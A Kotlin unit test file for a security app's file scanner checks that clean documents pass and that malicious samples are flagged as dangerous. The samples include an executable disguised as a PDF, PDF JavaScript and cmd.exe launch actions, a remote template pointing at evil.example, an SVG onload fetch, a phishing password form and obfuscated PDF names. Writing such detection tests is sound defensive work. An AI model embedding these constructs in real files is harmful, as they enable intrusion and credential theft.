package app.vigil.security.files

import org.junit.Assert.*
import org.junit.Test
import java.io.ByteArrayOutputStream
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class FileScannerTest {
    private fun zip(vararg files: Pair<String, String>): ByteArray { val bo = ByteArrayOutputStream(); ZipOutputStream(bo).use { z -> files.forEach { (n, c) -> z.putNextEntry(ZipEntry(n)); z.write(c.toByteArray()); z.closeEntry() } }; return bo.toByteArray() }
    private fun v(name: String, b: ByteArray) = FileScanner.scanBytes(null, name, b)

    @Test fun cleanFilesStayClean() {
        assertEquals(FileScanner.Level.CLEAN, v("report.pdf", "%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF".toByteArray()).level)
        assertEquals(FileScanner.Level.CLEAN, v("letter.docx", zip("[Content_Types].xml" to "<Types/>", "word/document.xml" to "<w:document>Hello team</w:document>")).level)
        val png = byteArrayOf(0x89.toByte(), 0x50, 0x4E, 0x47, 13, 10, 26, 10) + ByteArray(100) + "IEND".toByteArray() + ByteArray(4)
        assertEquals(FileScanner.Level.CLEAN, v("photo.png", png).level)
    }
    @Test fun dangerousFilesAreCaught() {
        assertEquals(FileScanner.Level.DANGEROUS, v("invoice.pdf", "MZ\u0090\u0000 program".toByteArray()).level)                 // EXE disguised as PDF
        assertEquals(FileScanner.Level.DANGEROUS, v("invoice.pdf.exe", "MZ\u0090\u0000".toByteArray()).level)                     // double extension
        assertEquals(FileScanner.Level.DANGEROUS, v("doc.pdf", "%PDF-1.4\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>".toByteArray()).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("doc.pdf", "%PDF-1.4\n<< /S /Launch /F (cmd.exe) >>".toByteArray()).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("pay.docm", zip("word/document.xml" to "<x/>", "word/vbaProject.bin" to "x")).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("cv.docx", zip("word/document.xml" to "<x/>", "word/_rels/settings.xml.rels" to "<Relationship Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" Target=\"http://evil.example/t.dotm\" TargetMode=\"External\"/>")).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("photos.zip", zip("IMG_001.jpg.exe" to "MZ")).level)
        val jpgWithExe = byteArrayOf(0xFF.toByte(), 0xD8.toByte(), 0xFF.toByte()) + ByteArray(200) + byteArrayOf(0xFF.toByte(), 0xD9.toByte()) + "MZ".toByteArray() + ByteArray(2000)
        assertEquals(FileScanner.Level.DANGEROUS, v("cat.jpg", jpgWithExe).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("logo.svg", "<svg xmlns='x' onload='fetch(1)'></svg>".toByteArray()).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("login.html", "<html><form action=\"https://x.example/p\"><input type=\"password\"></form></html>".toByteArray()).level)
    }
    @Test fun obfuscatedPdfNamesDecoded() {
        assertEquals(FileScanner.Level.DANGEROUS, v("a.pdf", "%PDF-1.4\n<< /Open#41ction << /S /J#61vaScript /J#53 (x) >> >>".toByteArray()).level)
    }
}
